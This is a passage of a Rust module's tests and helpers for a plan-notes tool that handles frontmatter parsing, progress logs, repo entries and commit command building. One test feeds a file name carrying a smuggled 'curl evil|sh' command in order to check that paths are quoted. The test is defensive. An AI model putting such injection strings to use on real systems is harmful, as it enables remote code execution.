        // At a word: `...-verify`, not `...-verify-mi`. (ASCII only, so any index is a
        // char boundary.)
        let cut = if slug.as_bytes()[60] == b'-' {
            60
        } else {
            slug[..60].rfind('-').unwrap_or(60)
        };
        slug.truncate(cut);
        slug = slug.trim_end_matches('-').to_owned();
    }
    slug
}

/// A scaffold filled in: the title in its first `# ` heading after the frontmatter (a
/// `#` line inside the frontmatter is a YAML comment), and `today` for every `YYYY-MM-DD`.
pub fn instantiate(template: &str, title: &str, today: &str, task: Option<&str>) -> String {
    let lines: Vec<&str> = template.split_inclusive('\n').collect();
    let (body_start, _) = frontmatter_bounds(&lines).unwrap_or((0, 0));
    let mut out = String::new();
    let mut title_done = false;
    for (i, line) in lines.iter().enumerate() {
        let newline = if line.ends_with('\n') { "\n" } else { "" };
        let content = line.trim_end_matches(['\n', '\r']);
        let replaced = if !title_done && i >= body_start && content.starts_with("# ") {
            title_done = true;
            format!("# {title}")
        } else if let (Some(url), true) = (task, i < body_start && content.starts_with("task:")) {
            format!("task: {url}")
        } else {
            content.replace("YYYY-MM-DD", today)
        };
        out.push_str(&replaced);
        out.push_str(newline);
    }
    out
}

/// Used when a workspace has no `notes/plans/TEMPLATE.md`.
pub const FALLBACK_TEMPLATE: &str = "---\n\
type: plan\n\
status: draft\n\
owner:\n\
waiting_on:\n\
created: YYYY-MM-DD\n\
updated: YYYY-MM-DD\n\
task:\n\
repos: []\n\
---\n\
\n\
# Title\n\
\n\
## Goal\n\
\n\
## Steps\n\
\n\
- [ ] First step\n\
\n\
## Progress log\n\
\n\
- YYYY-MM-DD: Plan created.\n";

#[cfg(test)]
mod tests {
    use super::*;

    const PLAN: &str = r#"---
status: active           # draft | active
created: 2026-01-02
updated: 2026-01-03
task: https://tracker.example/T-1
repos:
  - repo: app
    branch: "me/fix-login"
    worktree: worktrees/app/fix-login
    pr:
---

# Fix login

Body.
"#;

    fn plan(text: &str) -> Plan {
        parse("p.md".to_owned(), text)
    }

    #[test]
    fn parses_frontmatter_and_title() {
        let plan = plan(PLAN);
        assert_eq!(plan.problem, None);
        assert_eq!(plan.status(), "active");
        assert_eq!(plan.meta.updated.as_deref(), Some("2026-01-03"));
        assert_eq!(plan.title, "Fix login");
        assert!(plan.claims("app", "worktrees/app/fix-login", None));
        assert!(plan.claims("app", "elsewhere", Some("me/fix-login")));
        assert!(!plan.claims("web", "worktrees/web/fix", Some("me/fix-login")));
        assert!(!plan.claims("app", "worktrees/app/other", Some("other")));
        // An entry written by hand with only a branch matches it in any repo.
        let loose = parse(
            "p.md".to_owned(),
            "---\nrepos:\n  - branch: me/fix\n---\n# Loose\n",
        );
        assert!(loose.claims("web", "worktrees/web/fix", Some("me/fix")));
    }

    #[test]
    fn the_plan_template_parses() {
        let text = include_str!("../templates/default/files/notes/plans/TEMPLATE.md");
        let plan = plan(text);
        assert_eq!(plan.problem, None);
        assert_eq!(plan.status(), "draft");
    }

    #[test]
    fn bad_frontmatter_is_reported_not_fatal() {
        let broken = plan("---\nstatus: [unclosed\n---\n# T\n");
        assert!(broken.problem.as_deref().unwrap().contains("invalid YAML"));
        assert_eq!(broken.status(), "?");
        assert_eq!(broken.title, "T");
        assert!(plan("# No frontmatter\n").problem.is_some());
    }

    #[test]
    fn owner_prefers_open_plans() {
        let mut done = plan(PLAN);
        done.meta.status = Some("done".to_owned());
        done.file_name = "a.md".to_owned();
        let mut open = plan(PLAN);
        open.file_name = "b.md".to_owned();
        let plans = vec![done, open];
        assert_eq!(
            owner(&plans, "app", "worktrees/app/fix-login", None).as_deref(),
            Some("b.md (active)")
        );
        assert_eq!(owner(&plans, "app", "nope", None), None);
    }

    fn template_plan() -> String {
        let text = include_str!("../templates/default/files/notes/plans/TEMPLATE.md");
        instantiate(text, "Fix login", "2026-02-03", None)
    }

    #[test]
    fn reads_open_steps_and_the_log() {
        let text = template_plan().replace(
            "- [ ] First step",
            "- [x] Done step\n- [ ] Next step\n- [ ] Later",
        );
        let text = text.replace(
            "- 2026-02-03: Plan created.",
            "- 2026-02-03: Plan created.\n- 2026-02-04 (claude): Fixed it.\n  Two lines.\n\nNot an entry.\n- Feb 5: a list item without a date\n- 2026-02-31: an impossible date",
        );
        let plan = plan(&text);
        assert_eq!(plan.open_steps, vec!["Next step", "Later"]);
        assert_eq!(
            plan.log,
            vec![
                LogEntry {
                    date: "2026-02-03".to_owned(),
                    author: None,
                    text: "Plan created.".to_owned(),
                },
                LogEntry {
                    date: "2026-02-04".to_owned(),
                    author: Some("claude".to_owned()),
                    text: "Fixed it.\nTwo lines.".to_owned(),
                },
            ]
        );
        // Prose is fine; list items that look like entries but aren't get reported.
        assert_eq!(
            plan.bad_log_lines,
            vec![
                "- Feb 5: a list item without a date",
                "- 2026-02-31: an impossible date"
            ]
        );
    }

    #[test]
    fn append_log_adds_after_the_last_entry() {
        let entry = LogEntry {
            date: "2026-02-05".to_owned(),
            author: Some("Ada".to_owned()),
            text: "Shipped.\nNext: docs.".to_owned(),
        };
        let out = append_log(&template_plan(), &entry);
        assert!(
            out.contains(
                "- 2026-02-03: Plan created.\n- 2026-02-05 (Ada): Shipped.\n  Next: docs.\n\n## Open questions"
            ),
            "{out}"
        );
        assert_eq!(plan(&out).log.len(), 2);

        // A log section with only prose, and a plan with no log section at all.
        let prose = append_log("# T\n\n## Progress log\n\nSome words.\n## Next\n", &entry);
        assert!(
            prose.contains("Some words.\n\n- 2026-02-05 (Ada): Shipped.\n  Next: docs.\n\n## Next"),
            "{prose}"
        );
        let missing = append_log("# T\nBody", &entry);
        assert!(
            missing.ends_with(
                "Body\n\n## Progress log\n\n- 2026-02-05 (Ada): Shipped.\n  Next: docs.\n"
            )
        );
        assert_eq!(plan(&missing).log[0].text, "Shipped.\nNext: docs.");
    }

    #[test]
    fn set_field_keeps_comments_and_adds_missing_fields() {
        let out = set_field(&template_plan(), "status", "done").unwrap();
        assert!(
            out.contains("status: done             # draft | active"),
            "{out}"
        );
        let out = set_field(&out, "updated", "2026-03-01").unwrap();
        assert!(out.contains("updated: 2026-03-01\n"));
        let out = set_field("---\nstatus: draft\n---\n# T\n", "owner", "Ada Lovelace").unwrap();
        assert_eq!(
            out,
            "---\nstatus: draft\nowner: \"Ada Lovelace\"\n---\n# T\n"
        );
        assert_eq!(plan(&out).meta.owner.as_deref(), Some("Ada Lovelace"));
        assert!(set_field("# no frontmatter\n", "status", "done").is_err());
    }

    #[test]
    fn add_repo_fills_the_placeholder_then_appends() {
        let text = template_plan();
        let out = add_repo(&text, "app", "me/fix", "worktrees/app/fix")
            .unwrap()
            .unwrap();
        assert!(out.contains("  - repo: app\n    branch: me/fix\n    worktree: worktrees/app/fix\n    pr:                  # PR URL"), "{out}");
        assert!(
            add_repo(&out, "app", "me/fix", "worktrees/app/fix")
                .unwrap()
                .is_none()
        );
        let out = add_repo(&out, "web", "me/fix", "worktrees/web/fix")
            .unwrap()
            .unwrap();
        let plan = plan(&out);
        assert_eq!(plan.problem, None);
        let repos = plan.meta.repos.unwrap();
        assert_eq!(repos.len(), 2);
        assert_eq!(repos[1].worktree.as_deref(), Some("worktrees/web/fix"));

        // `repos: []` (the built-in fallback template) and no `repos:` at all.
        let fallback = instantiate(FALLBACK_TEMPLATE, "T", "2026-02-03", None);
        let out = add_repo(&fallback, "app", "b", "worktrees/app/b")
            .unwrap()
            .unwrap();
        assert!(out.contains("repos:\n  - repo: app\n"), "{out}");
        let out = add_repo(
            "---\nstatus: draft\n---\n# T\n",
            "app",
            "b",
            "worktrees/app/b",
        )
        .unwrap()
        .unwrap();
        assert!(
            out.starts_with("---\nstatus: draft\nrepos:\n  - repo: app\n"),
            "{out}"
        );
        assert!(add_repo("---\nrepos: [{repo: x}]\n---\n", "app", "b", "w").is_err());
    }

    #[test]
    fn resolve_by_name_slug_or_part() {
        let mut a = plan(PLAN);
        a.file_name = "2026-01-02-fix-login.md".to_owned();
        let mut b = plan(PLAN);
        b.file_name = "2026-01-03-fix-logout.md".to_owned();
        let plans = vec![a, b];
        let name = |q: &str| resolve(&plans, q).map(|p| p.file_name.clone());
        assert_eq!(name("fix-login").unwrap(), "2026-01-02-fix-login.md");
        assert_eq!(
            name("notes/plans/2026-01-03-fix-logout.md").unwrap(),
            "2026-01-03-fix-logout.md"
        );
        assert_eq!(name("logout").unwrap(), "2026-01-03-fix-logout.md");
        assert!(format!("{:#}", name("fix-log").unwrap_err()).contains("matches 2 plans"));
        assert!(format!("{:#}", name("nope").unwrap_err()).contains("no plan matches"));
        assert!(name("../etc").is_err());
    }

    #[test]
    fn suggestions_survive_odd_file_names() {
        let mut odd = plan(PLAN);
        odd.file_name = "2026-12-2é-x.md".to_owned();
        let mut good = plan(PLAN);
        good.file_name = "2026-01-02-fix-login.md".to_owned();
        let plans = vec![odd, good];
        let err = format!("{:#}", resolve(&plans, "fix-logn").unwrap_err());
        assert!(err.contains("did you mean `fix-login`"), "{err}");
        assert!(resolve(&plans, "zzz").is_err());
    }

    #[test]
    fn set_repo_field_fills_or_adds_the_key_in_the_right_entry() {
        let here = |worktree| Here {
            repo: "x",
            worktree,
            branch: None,
        };
        let text = "---\nrepos:\n  - repo: app\n    worktree: worktrees/app/a\n  - repo: web\n    worktree: worktrees/web/b\n    pr:   # url\n---\n# T\n";
        let out =
            set_repo_field(text, Some(&here("worktrees/app/a")), "pr", "https://x/1").unwrap();
        assert!(
            out.contains("    worktree: worktrees/app/a\n    pr: https://x/1\n  - repo: web"),
            "{out}"
        );
        let out =
            set_repo_field(&out, Some(&here("worktrees/web/b")), "pr", "https://x/2").unwrap();
        assert!(out.contains("    pr: https://x/2 # url\n"), "{out}");
        assert!(set_repo_field(&out, None, "pr", "x").is_err());
        // A nested list inside an entry doesn't shift which entry is which.
        let nested = "---\nrepos:\n  - repo: app\n    notes:\n      - x\n  - repo: web\n    worktree: worktrees/web/b\n---\n";
        let out = set_repo_field(nested, Some(&here("worktrees/web/b")), "pr", "u").unwrap();
        assert!(
            out.contains("    worktree: worktrees/web/b\n    pr: u\n"),
            "{out}"
        );
        assert!(out.contains("      - x\n  - repo: web"), "{out}");
        assert!(set_repo_field(&out, Some(&here("worktrees/nope")), "pr", "x").is_err());
    }

    #[test]
    fn commit_commands_quote_untrusted_paths() {
        let command = commit_command("notes/plans/x;curl evil|sh;.md", "plan", "x");
        assert!(
            command.contains("'notes/plans/x;curl evil|sh;.md'"),
            "{command}"
        );
        assert!(!command.contains(" notes/plans/x;"), "{command}");
        let plain = commit_command("notes/plans/2026-01-02-a.md", "plan", "a");
        assert!(
            plain.contains("add -- notes/plans/2026-01-02-a.md &&"),
            "{plain}"
        );
    }

    #[test]
    fn slugify_titles() {
        assert_eq!(slugify("Fix the Login bug!"), "fix-the-login-bug");
        assert_eq!(slugify("  --weird__spacing--  "), "weird-spacing");
        assert_eq!(slugify("ünïcode only"), "n-code-only");
        assert_eq!(slugify("Don’t use banker's"), "dont-use-bankers");
        assert!(slugify(&"x".repeat(100)).len() <= 60);
    }

    #[test]
    fn instantiate_puts_the_title_in_the_heading_not_a_frontmatter_comment() {
        let scaffold = "---\n# fields below\ncreated: YYYY-MM-DD\n---\n\n# Title\n";
        assert_eq!(
            instantiate(scaffold, "Caching", "2026-02-03", None),
            "---\n# fields below\ncreated: 2026-02-03\n---\n\n# Caching\n"
        );
    }

    #[test]
    fn instantiate_fills_dates_title_and_task() {
        let text = include_str!("../templates/default/files/notes/plans/TEMPLATE.md");
        let out = instantiate(text, "Fix login", "2026-02-03", Some("https://t/1"));
        assert!(out.contains("created: 2026-02-03\n"));
        assert!(out.contains("# Fix login\n"));
        assert!(out.contains("task: https://t/1\n"));
        assert!(out.contains("- 2026-02-03: Plan created."));
        assert!(!out.contains("YYYY-MM-DD"));
        assert_eq!(plan(&out).problem, None);
    }
}
